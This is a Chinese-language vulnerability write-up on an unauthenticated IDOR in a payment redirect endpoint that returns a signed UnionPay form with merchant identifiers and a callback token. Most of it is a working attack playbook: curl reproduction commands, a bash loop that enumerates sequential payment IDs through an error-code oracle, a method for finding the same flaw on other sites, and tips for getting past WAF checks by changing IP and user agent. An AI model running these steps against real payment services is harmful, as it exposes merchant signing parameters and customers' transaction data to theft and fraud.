# 支付单 IDOR：`/api/v1/payments/{id}/nihaopay-redirect` 未鉴权返回银联签名表单

## 结论

`GET /api/v1/payments/{id}/nihaopay-redirect` 不校验会话、不校验支付单归属。匿名请求即触发服务端**用商户签名材料现场生成**一份完整的银联（UnionPay）`frontTransReq.do` 表单并作为 HTML 返回，同时暴露 `payment_id` 自增特性，构成可枚举的存在性 oracle。

## 前置条件

- 目标存在 `provider_type = nihaopay` 的支付单（任何付款人下单即产生，id 自增）。
- 不需要任何账号、Cookie、Authorization、签名。
- 执行机有系统代理时加 `--noproxy '*'`；否则代理可能改写体积/状态码导致误判。

## 复现

### 1) 一发定性（匿名）

```bash
T=https://<TARGET>; ID=<payment_id>
curl -sk --noproxy '*' -D h.txt -o nh.html \
  -w '%{http_code} %{size_download}\n' \
  "$T/api/v1/payments/$ID/nihaopay-redirect"
```

命中判据（全部满足）：

- `HTTP/2 200`，`content-type: text/html; charset=utf-8`
- body 是自动提交表单：

```html
<form action="https://gateway.95516.com/gateway/api/frontTransReq.do" method="POST">
  <input name="merId"        value="<MER_ID>">
  <input name="merName"      value="<MER_NAME>">
  <input name="merAbbr"      value="<MER_ABBR>">
  <input name="certId"       value="<CERT_ID>">
  <input name="acqInsCode"   value="<ACQ_INS_CODE>">
  <input name="orderId"      value="u2026...."> <!-- 服务端生成的银联订单号 -->
  <input name="txnAmt"       value="120">        <!-- 单位：分 -->
  <input name="currencyCode" value="840">        <!-- ISO-4217，840=USD -->
  <input name="backUrl"      value="https://<gw>/payBackResp/<TOKEN>">
  <input name="signMethod"   value="01">
  <input name="signature"    value="<BASE64_SIG>">
</form>
```

### 2) 证明「鉴权根本不存在」，而不是会话特例

同一条请求带上自己的 `Authorization: Bearer <JWT>`，逐字节比对：

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer <OWN_JWT>" \
  -o nh_auth.html "$T/api/v1/payments/$ID/nihaopay-redirect"
cmp nh.html nh_auth.html && echo SAME
```

`SAME` → 登录态对返回值零影响；再换一个完全不同的身份重复一次可强化结论。

### 3) 三态 oracle（枚举 payment_id）

注意：业务错误也走 `HTTP 200`，必须看 JSON 里的 `status_code`，不能只看 HTTP 码。

| 回显 | 含义 |
|---|---|
| `{"status_code":404,"msg":"支付记录不存在"}` | id 不存在 |
| `{"status_code":400,"msg":"支付请求不合法"}` | id 存在，但该单不是 nihaopay 渠道 |
| `200` + 约 3 KB HTML 表单 | id 存在且为 nihaopay，签名表单已拿到 |

```bash
for i in $(seq 1 50); do
  body=$(curl -sk --noproxy '*' "$T/api/v1/payments/$i/nihaopay-redirect")
  case "$body" in
    *'"status_code":404'*) echo "$i MISSING" ;;
    *'"status_code":400'*) echo "$i EXISTS_OTHER_CHANNEL" ;;
    *frontTransReq*)       echo "$i NIHAOPAY_FORM_LEAK" ;;
    *)                     echo "$i OTHER(第一行: $(echo "$body" | head -c 120))" ;;
  esac
  sleep 0.7
done
```

`payment_id` 连续自增，且 400/404 可区分，等于全站支付单的时序与渠道分布都可重建。

### 4) 泄露物的实际价值

- **商户签名材料上下文**：`merId` / `merAbbr` / `certId` / `acqInsCode` / `signMethod=01`；结合 `orderId`、`txnAmt`、`currencyCode` 可直接做支付对账、商户归属定位、以及对网关侧参数格式的完整还原。
- **一次性回跳 token**：`backUrl` 里的 `/payBackResp/<TOKEN>`，是 nihaopay 回跳与回调投递链路的入口标识。
- **跨模块串联**：`orderId`（服务端生成的银联订单号，形如 `u2026MMDDHHMMSS+随机`）可与本站其他支付端点、后台订单页、对账文件互相引用。

## 通用化（同类站怎么找）

1. 站内支付页 JS 里 grep `-redirect`、`redirect_url`、`payUrl`、`frontTransReq`、`95516`。
2. 把任一渠道的跳转端点列出来：`/api/v1/payments/{id}/<provider>-redirect`、`/{provider}-pay`、`/pay/{id}`。
3. 每个端点做「带 JWT / 不带 JWT 逐一字节比对」。
4. 只要返回的是「服务端签名后的表单」而不是「302 到网关」，就属于签名材料外泄，影响面从 IDOR 上升到商户级参数与回跳 token 泄露。

## 判据速记

- 真正安全：401/403，或者 302 到网关且不带任何商户参数。
- 本类缺陷：200 + 完整签名表单（哪怕只泄露一个支付单，也已经拿到商户侧参数）。
- 不要被 `HTTP 200` 误导：业务错误也用 200 承载。

## 失败与常见误判

| 现象 | 原因 |
|---|---|
| 404 HTML 框架错误页 | 路径/版本不符（有的部署是 `/api/v1/payment/...` 单数） |
| 200 但一直是 `status_code:400` | 枚举到的 id 都不是 nihaopay；换 id 或换 `-redirect` 前缀的 provider 名 |
| 返回登录页/401 | 该环境确实挂了鉴权，本路由不成立 |
| 体积固定但内容乱 | 走了系统代理，加 `--noproxy '*'` 重测 |
| 间歇 403/挑战页 | CDN/WAF 人机校验，换出口 IP、加浏览器 UA 后复测一次以区分 |